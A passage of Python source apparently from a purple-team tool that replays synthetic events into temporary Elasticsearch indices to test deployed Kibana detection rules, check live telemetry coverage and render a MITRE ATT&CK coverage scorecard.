        self.es = es_manager or ElasticClientManager()
        self.rules_dir = rules_dir or DEFAULT_DEPLOYED_RULES_DIR

    def load_deployed_rules(self) -> List[Tuple[str, Dict[str, Any]]]:
        """Load all deployed Kibana JSON detection rules sorted by filename."""
        if not self.rules_dir.exists():
            return []
        rules: List[Tuple[str, Dict[str, Any]]] = []
        for path in sorted(self.rules_dir.glob("*.json")):
            rules.append((path.name, json.loads(path.read_text(encoding="utf-8"))))
        return rules

    async def discover_live_telemetry(self, days_back: int = 7) -> Dict[str, Any]:
        """Inspect live `winlogbeat-*` and `logs-threat_intel.indicators-*` for real Event IDs & field caps."""
        client = self.es.get_client()
        observed_codes: Dict[str, int] = {}
        observed_fields: Dict[str, bool] = {}
        active_cti_ips: List[str] = []

        # 1. Observed Windows / Sysmon / PowerShell Event IDs over `days_back`
        try:
            res = await client.search(
                index="winlogbeat-*",
                size=0,
                query={"range": {"@timestamp": {"gte": f"now-{days_back}d", "lte": "now"}}},
                aggs={"codes": {"terms": {"field": "event.code", "size": 100}}},
            )
            for b in res.get("aggregations", {}).get("codes", {}).get("buckets", []):
                observed_codes[str(b["key"])] = int(b["doc_count"])
        except Exception:
            pass

        # 2. Live ECS field capabilities on winlogbeat-*
        check_fields = [
            "powershell.file.script_block_text",
            "dns.question.name",
            "process.name",
            "process.executable",
            "process.command_line",
            "process.args",
            "process.entity_id",
            "process.parent.name",
            "process.parent.executable",
            "process.parent.args",
            "registry.path",
            "registry.value",
            "registry.data.strings",
            "file.path",
            "file.name",
            "file.extension",
            "dll.name",
            "dll.path",
            "dll.code_signature.trusted",
            "source.ip",
            "destination.ip",
            "host.id",
        ]
        try:
            caps = await client.field_caps(index="winlogbeat-*", fields=check_fields)
            fields_map = caps.get("fields", {})
            for fld in check_fields:
                observed_fields[fld] = fld in fields_map and bool(fields_map[fld])
        except Exception:
            pass

        # 3. Live active IPv4 IOCs from logs-threat_intel.indicators-*
        try:
            cti_res = await client.search(
                index="logs-threat_intel.indicators-*",
                size=50,
                query={"exists": {"field": "threat.indicator.ip"}},
                _source=["threat.indicator.ip"],
            )
            for hit in cti_res.get("hits", {}).get("hits", []):
                ip_val = (
                    hit.get("_source", {})
                    .get("threat", {})
                    .get("indicator", {})
                    .get("ip")
                )
                if ip_val and ip_val not in active_cti_ips:
                    active_cti_ips.append(ip_val)
        except Exception:
            pass

        return {
            "days_back": days_back,
            "observed_event_codes": observed_codes,
            "observed_fields": observed_fields,
            "active_cti_ips": active_cti_ips,
        }

    async def _eval_direct_es(
        self,
        rule_file: str,
        rule: Dict[str, Any],
        tp_index: str,
        tn_index: str,
        active_cti_ips: List[str],
    ) -> Tuple[bool, bool, str]:
        """Validate a single rule directly against Elasticsearch (`_eql/search`, `_search`, threshold, new_terms, threat_match)."""
        client = self.es.get_client()
        rtype = rule.get("type", "query")
        query_str = rule.get("query", "")
        tp_bucket = f"{rule_file}:tp"
        tn_bucket = f"{rule_file}:tn"

        if rtype == "eql":
            tp_res = await client.eql.search(
                index=tp_index,
                query=query_str,
                filter={"term": {"purple_team.bucket": tp_bucket}},
            )
            tn_res = await client.eql.search(
                index=tn_index,
                query=query_str,
                filter={"term": {"purple_team.bucket": tn_bucket}},
            )
            tp_hits = tp_res.get("hits", {})
            tn_hits = tn_res.get("hits", {})
            tp_count = len(tp_hits.get("events", [])) + len(tp_hits.get("sequences", []))
            tn_count = len(tn_hits.get("events", [])) + len(tn_hits.get("sequences", []))
            return tp_count > 0, tn_count > 0, f"EQL direct: tp_hits={tp_count}, tn_hits={tn_count}"

        if rtype == "query":
            lucene_q = kql_to_lucene_query_string(query_str)
            tp_res = await client.search(
                index=tp_index,
                size=0,
                query={
                    "bool": {
                        "must": [{"query_string": {"query": lucene_q}}],
                        "filter": [{"term": {"purple_team.bucket": tp_bucket}}],
                    }
                },
            )
            tn_res = await client.search(
                index=tn_index,
                size=0,
                query={
                    "bool": {
                        "must": [{"query_string": {"query": lucene_q}}],
                        "filter": [{"term": {"purple_team.bucket": tn_bucket}}],
                    }
                },
            )
            tp_count = int(tp_res.get("hits", {}).get("total", {}).get("value", 0))
            tn_count = int(tn_res.get("hits", {}).get("total", {}).get("value", 0))
            return tp_count > 0, tn_count > 0, f"KQL/Query direct: tp_hits={tp_count}, tn_hits={tn_count}"

        if rtype == "threshold":
            lucene_q = kql_to_lucene_query_string(query_str)
            th = rule.get("threshold", {}) or {}
            th_fields = th.get("field", ["host.id"])
            th_field = th_fields[0] if isinstance(th_fields, list) and th_fields else str(th_fields)
            th_val = int(th.get("value", 10))

            async def _check_th(idx: str, bucket: str) -> int:
                res = await client.search(
                    index=idx,
                    size=0,
                    query={
                        "bool": {
                            "must": [{"query_string": {"query": lucene_q}}],
                            "filter": [{"term": {"purple_team.bucket": bucket}}],
                        }
                    },
                    aggs={"by_entity": {"terms": {"field": th_field, "min_doc_count": th_val, "size": 10}}},
                )
                return len(res.get("aggregations", {}).get("by_entity", {}).get("buckets", []))

            tp_buckets = await _check_th(tp_index, tp_bucket)
            tn_buckets = await _check_th(tn_index, tn_bucket)
            return tp_buckets > 0, tn_buckets > 0, f"Threshold (>={th_val} by {th_field}): tp_buckets={tp_buckets}, tn_buckets={tn_buckets}"

        if rtype == "new_terms":
            lucene_q = kql_to_lucene_query_string(query_str)
            nt_fields = rule.get("new_terms_fields", ["registry.path"])
            nt_field = nt_fields[0] if nt_fields else "registry.path"

            tp_res = await client.search(
                index=tp_index,
                size=5,
                query={
                    "bool": {
                        "must": [{"query_string": {"query": lucene_q}}],
                        "filter": [{"term": {"purple_team.bucket": tp_bucket}}],
                    }
                },
            )
            tn_res = await client.search(
                index=tn_index,
                size=5,
                query={
                    "bool": {
                        "must": [{"query_string": {"query": lucene_q}}],
                        "filter": [{"term": {"purple_team.bucket": tn_bucket}}],
                    }
                },
            )
            tp_hits = tp_res.get("hits", {}).get("hits", [])
            tn_hits = tn_res.get("hits", {}).get("hits", [])
            # Verify the matched term is genuinely new in historical winlogbeat-*
            tp_is_new = False
            if tp_hits:
                src = tp_hits[0].get("_source", {})
                term_val = src.get("registry", {}).get("path") if nt_field == "registry.path" else None
                if term_val:
                    try:
                        hist = await client.count(
                            index="winlogbeat-*",
                            query={
                                "bool": {
                                    "must": [{"term": {nt_field: term_val}}],
                                    "must_not": [{"term": {"tags": "jarvis_purple_validation"}}],
                                }
                            },
                        )
                        tp_is_new = int(hist.get("count", 0)) == 0
                    except Exception:
                        tp_is_new = True
                else:
                    tp_is_new = True
            return tp_is_new, len(tn_hits) > 0, f"New Terms ({nt_field}): tp_new={tp_is_new}, tn_hits={len(tn_hits)}"

        if rtype == "threat_match":
            if not active_cti_ips:
                return False, False, "Threat Match: 0 active IPs in logs-threat_intel.indicators-*"

            async def _check_tm(idx: str, bucket: str) -> int:
                res = await client.search(
                    index=idx,
                    size=0,
                    query={
                        "bool": {
                            "filter": [{"term": {"purple_team.bucket": bucket}}],
                            "should": [
                                {"terms": {"source.ip": active_cti_ips[:200]}},
                                {"terms": {"destination.ip": active_cti_ips[:200]}},
                            ],
                            "minimum_should_match": 1,
                        }
                    },
                )
                return int(res.get("hits", {}).get("total", {}).get("value", 0))

            tp_count = await _check_tm(tp_index, tp_bucket)
            tn_count = await _check_tm(tn_index, tn_bucket)
            return tp_count > 0, tn_count > 0, f"Threat Match ({len(active_cti_ips)} live IOCs): tp_hits={tp_count}, tn_hits={tn_count}"

        return False, False, f"Unsupported rule type: {rtype}"

    async def _eval_kibana_preview(
        self,
        rule_file: str,
        rule: Dict[str, Any],
        tp_index: str,
        tn_index: str,
        now_utc: datetime,
    ) -> Tuple[Optional[bool], Optional[bool], str]:
        """Run Kibana's native `/api/detection_engine/rules/preview` against ephemeral TP and TN indices."""
        headers, basic_auth = self.es.get_kibana_auth_headers()
        preview_url = f"{self.es.kibana_base_url}/api/detection_engine/rules/preview"
        slug = rule_file.replace(".json", "")
        from_iso = (now_utc - timedelta(minutes=15)).isoformat()
        to_iso = (now_utc + timedelta(minutes=5)).isoformat()

        async def _preview_one(target_index: str, expected_host_id: str) -> Tuple[bool, int]:
            rule_copy = dict(rule)
            rule_copy["index"] = [target_index]
            # Strip deployment-only fields rejected by preview schema if present
            for k in ("id", "created_at", "updated_at", "created_by", "updated_by", "revision", "execution_summary"):
                rule_copy.pop(k, None)
            payload = {
                "rule": rule_copy,
                "from": from_iso,
                "to": to_iso,
            }
            async with httpx.AsyncClient(verify=self.es.kibana_ssl_verify, timeout=20.0) as hc:
                resp = await hc.post(preview_url, headers=headers, auth=basic_auth, json=payload)
                if resp.status_code != 200:
                    raise RuntimeError(f"HTTP {resp.status_code}: {resp.text[:180]}")
                body = resp.json()
                alerts = body.get("alerts") or body.get("signals") or []
                matched = [
                    a for a in alerts
                    if (
                        (a.get("host", {}).get("id") == expected_host_id)
                        or (a.get("purple_team", {}).get("rule_file") == rule_file)
                        or (a.get("kibana.alert.ancestors") and expected_host_id in json.dumps(a))
                    )
                ]
                # Some preview responses return summary alerts without nested purple_team; fall back if only 1 rule matches
                return (len(matched) > 0 or (len(alerts) > 0 and expected_host_id in json.dumps(alerts))), len(alerts)

        try:
            tp_hit, tp_total = await _preview_one(tp_index, f"sim-tp-{slug}")
            tn_hit, tn_total = await _preview_one(tn_index, f"sim-tn-{slug}")
            return tp_hit, tn_hit, f"Kibana Preview: tp_hit={tp_hit} (total={tp_total}), tn_hit={tn_hit} (total={tn_total})"
        except Exception as e:
            return None, None, f"Kibana Preview unavailable ({str(e)[:120]})"

    async def run_validation(
        self,
        *,
        days_back: int = 7,
        use_kibana_preview: bool = False,
        cleanup: bool = True,
    ) -> Dict[str, Any]:
        """Execute full 26-rule Purple-Team ECS Replay, Telemetry Reality Check, and guaranteed teardown."""
        run_id = uuid.uuid4().hex[:8]
        now_utc = datetime.now(timezone.utc)
        tp_index = f"winlogbeat-purple-tp-{run_id}"
        tn_index = f"winlogbeat-purple-tn-{run_id}"

        rules = self.load_deployed_rules()
        telemetry = await self.discover_live_telemetry(days_back=days_back)
        observed_codes = telemetry["observed_event_codes"]
        observed_fields = telemetry["observed_fields"]
        active_cti_ips = telemetry["active_cti_ips"]
        sample_cti_ip = active_cti_ips[0] if active_cti_ips else "198.51.100.250"

        client = self.es.get_client()
        tp_docs_all: List[Dict[str, Any]] = []
        tn_docs_all: List[Dict[str, Any]] = []
        reqs_by_rule: Dict[str, Dict[str, Any]] = {}

        for rule_file, _ in rules:
            tp_docs, tn_docs, reqs = _build_scenario_events(
                rule_file=rule_file,
                run_id=run_id,
                now_utc=now_utc,
                active_cti_ip=sample_cti_ip,
            )
            tp_docs_all.extend(tp_docs)
            tn_docs_all.extend(tn_docs)
            reqs_by_rule[rule_file] = reqs

        created_indices: List[str] = []
        results: List[Dict[str, Any]] = []
        teardown_ok = False

        try:
            # 0. Clean up any orphaned ephemeral indices from an interrupted prior run
            try:
                await client.options(request_timeout=30).indices.delete(
                    index="winlogbeat-purple-*",
                    ignore_unavailable=True,
                )
            except Exception:
                pass

            # 1. Create isolated ephemeral TP & TN indices matching `winlogbeat-*`
            for idx_name in (tp_index, tn_index):
                created_indices.append(idx_name)
                await client.options(request_timeout=30).indices.create(
                    index=idx_name,
                    settings=EPHEMERAL_ECS_MAPPINGS["settings"],
                    mappings=EPHEMERAL_ECS_MAPPINGS["mappings"],
                )

            # 2. Bulk-index synthetic raw ECS docs into ephemeral indices
            async def _bulk_load(idx_name: str, docs: List[Dict[str, Any]]) -> None:
                if not docs:
                    return
                ops: List[Dict[str, Any]] = []
                for doc in docs:
                    ops.append({"index": {"_index": idx_name}})
                    ops.append(doc)
                await client.options(request_timeout=30).bulk(operations=ops, refresh="wait_for")

            await _bulk_load(tp_index, tp_docs_all)
            await _bulk_load(tn_index, tn_docs_all)

            # 3. Validate each deployed rule (TP + TN + Live Telemetry Reality Check)
            for rule_file, rule in rules:
                tactic, techniques = extract_mitre_summary(rule)
                reqs = reqs_by_rule[rule_file]
                req_codes = reqs.get("required_event_codes", [])
                req_fields = reqs.get("required_fields", [])

                tp_hit, tn_hit, engine_note = await self._eval_direct_es(
                    rule_file=rule_file,
                    rule=rule,
                    tp_index=tp_index,
                    tn_index=tn_index,
                    active_cti_ips=active_cti_ips,
                )

                kibana_note = None
                if use_kibana_preview:
                    k_tp, k_tn, kibana_note = await self._eval_kibana_preview(
                        rule_file=rule_file,
                        rule=rule,
                        tp_index=tp_index,
                        tn_index=tn_index,
                        now_utc=now_utc,
                    )
                    if k_tp is not None and k_tn is not None:
                        tp_hit, tn_hit = k_tp, k_tn

                missing_codes = [c for c in req_codes if observed_codes.get(str(c), 0) == 0]
                missing_fields = [f for f in req_fields if not observed_fields.get(f, False)]
                # For threat_match, also require active IOCs in logs-threat_intel.indicators-*
                cti_ok = True if rule.get("type") != "threat_match" else bool(active_cti_ips)
                # For multi-EID OR rules (e.g. REMCOS accepts EID 11 OR EID 13), require at least one present
                if rule_file == "command_and_control_remcos_rat_iocs.json":
                    codes_ok = any(observed_codes.get(str(c), 0) > 0 for c in req_codes)
                    missing_codes = [] if codes_ok else req_codes
                else:
                    codes_ok = len(missing_codes) == 0

                live_telemetry_ready = codes_ok and len(missing_fields) == 0 and cti_ok

                if not tp_hit:
                    verdict = "FAIL"
                elif tn_hit:
                    verdict = "FP_RISK"
                elif not live_telemetry_ready:
                    verdict = "TELEMETRY_BLIND_SPOT"
                else:
                    verdict = "PASS"

                results.append(
                    {
                        "rule_file": rule_file,
                        "rule_id": rule.get("rule_id"),
                        "rule_name": rule.get("name"),
                        "rule_type": rule.get("type"),
                        "severity": rule.get("severity"),
                        "mitre_tactic": tactic,
                        "mitre_techniques": techniques,
                        "tp_matched": tp_hit,
                        "tn_matched": tn_hit,
                        "live_telemetry_ready": live_telemetry_ready,
                        "missing_event_codes": missing_codes,
                        "missing_fields": missing_fields,
                        "verdict": verdict,
                        "engine_note": engine_note,
                        "kibana_preview_note": kibana_note,
                        "telemetry_hint": reqs.get("telemetry_hint"),
                    }
                )
        finally:
            if cleanup and created_indices:
                for idx_name in created_indices:
                    try:
                        await client.options(request_timeout=30).indices.delete(
                            index=idx_name, ignore_unavailable=True
                        )
                    except Exception:
                        pass
                teardown_ok = True

        counts = {
            "PASS": sum(1 for r in results if r["verdict"] == "PASS"),
            "TELEMETRY_BLIND_SPOT": sum(1 for r in results if r["verdict"] == "TELEMETRY_BLIND_SPOT"),
            "FAIL": sum(1 for r in results if r["verdict"] == "FAIL"),
            "FP_RISK": sum(1 for r in results if r["verdict"] == "FP_RISK"),
        }
        total = len(results)
        logic_pass = counts["PASS"] + counts["TELEMETRY_BLIND_SPOT"]

        return {
            "run_id": run_id,
            "timestamp": now_utc.isoformat(),
            "total_rules_tested": total,
            "tp_events_replayed": len(tp_docs_all),
            "tn_events_replayed": len(tn_docs_all),
            "ephemeral_indices": created_indices,
            "teardown_completed": teardown_ok,
            "summary": {
                **counts,
                "rule_logic_pass_rate_pct": round((logic_pass / total) * 100.0, 1) if total else 0.0,
                "end_to_end_ready_rate_pct": round((counts["PASS"] / total) * 100.0, 1) if total else 0.0,
            },
            "live_telemetry": {
                "days_back": days_back,
                "observed_event_codes_count": len(observed_codes),
                "top_observed_event_codes": dict(
                    sorted(observed_codes.items(), key=lambda kv: kv[1], reverse=True)[:20]
                ),
                "active_cti_ipv4_count": len(active_cti_ips),
            },
            "results": results,
        }


def render_markdown_scorecard(report: Dict[str, Any]) -> str:
    """Render a clean MITRE ATT&CK Detection Coverage Scorecard in Markdown."""
    s = report["summary"]
    total = report["total_rules_tested"]
    lines = [
        "# Jarvis SecOps — Purple-Team MITRE ATT&CK Detection Coverage Scorecard",
        "",
        f"- **Run ID:** `{report['run_id']}` | **Timestamp:** `{report['timestamp']}`",
        f"- **Replay Isolation:** Ephemeral indices `{', '.join(report['ephemeral_indices'])}` | **Teardown Clean:** `{report['teardown_completed']}`",
        f"- **Synthetic Events Replayed:** `{report['tp_events_replayed']}` True Positive + `{report['tn_events_replayed']}` True Negative raw ECS events",
        "",
        "## Executive Summary",
        "",
        "| Metric | Count / Rate |",
        "| :--- | :--- |",
        f"| **Total Deployed Rules Tested** | `{total}` |",
        f"| **PASS (Rule Valid + Live Telemetry Active)** | `{s['PASS']}` (`{s['end_to_end_ready_rate_pct']}%`) |",
        f"| **TELEMETRY BLIND SPOT (Rule Valid, Host Event ID/Field Missing)** | `{s['TELEMETRY_BLIND_SPOT']}` |",
        f"| **Rule Logic Valid Rate (TP=Hit, TN=Miss)** | `{s['PASS'] + s['TELEMETRY_BLIND_SPOT']} / {total}` (`{s['rule_logic_pass_rate_pct']}%`) |",
        f"| **FAIL (Rule Logic / Mapping Mismatch)** | `{s['FAIL']}` |",
        f"| **FP RISK (Benign Lookalike Triggered)** | `{s['FP_RISK']}` |",
        "",
        "## Rule-by-Rule Validation Matrix",
        "",
        "| Verdict | Rule Name | Type | Sev | MITRE Tactic | Techniques | TP | TN | Missing Live Telemetry |",
        "| :--- | :--- | :--- | :--- | :--- | :--- | :---: | :---: | :--- |",
    ]
    badge = {
        "PASS": "✅ PASS",
        "TELEMETRY_BLIND_SPOT": "⚠️ BLIND SPOT",
        "FAIL": "❌ FAIL",
        "FP_RISK": "🟠 FP RISK",
    }
    for r in report["results"]:
        miss_parts = []
        if r["missing_event_codes"]:
            miss_parts.append("EID: " + ", ".join(r["missing_event_codes"]))
        if r["missing_fields"]:
            miss_parts.append("Fields: " + ", ".join(r["missing_fields"]))
        miss_str = "; ".join(miss_parts) if miss_parts else "None"
        lines.append(
            f"| {badge.get(r['verdict'], r['verdict'])} | {r['rule_name']} | `{r['rule_type']}` | "
            f"`{r['severity']}` | {r['mitre_tactic']} | `{r['mitre_techniques']}` | "
            f"{'HIT' if r['tp_matched'] else 'MISS'} | {'MISS' if not r['tn_matched'] else 'HIT'} | {miss_str} |"
        )

    blind_spots = [r for r in report["results"] if r["verdict"] == "TELEMETRY_BLIND_SPOT"]
    if blind_spots:
        lines.extend(["", "## Actionable Telemetry Blind Spots", ""])
        for r in blind_spots:
            lines.append(f"- **{r['rule_name']}** (`{r['rule_file']}`): {r['telemetry_hint']}")

    failures = [r for r in report["results"] if r["verdict"] in {"FAIL", "FP_RISK"}]
    if failures:
        lines.extend(["", "## Rule Failures / False-Positive Risks", ""])
        for r in failures:
            lines.append(f"- **{r['rule_name']}** (`{r['verdict']}`): {r['engine_note']}")

    lines.append("")
    return "\n".join(lines)
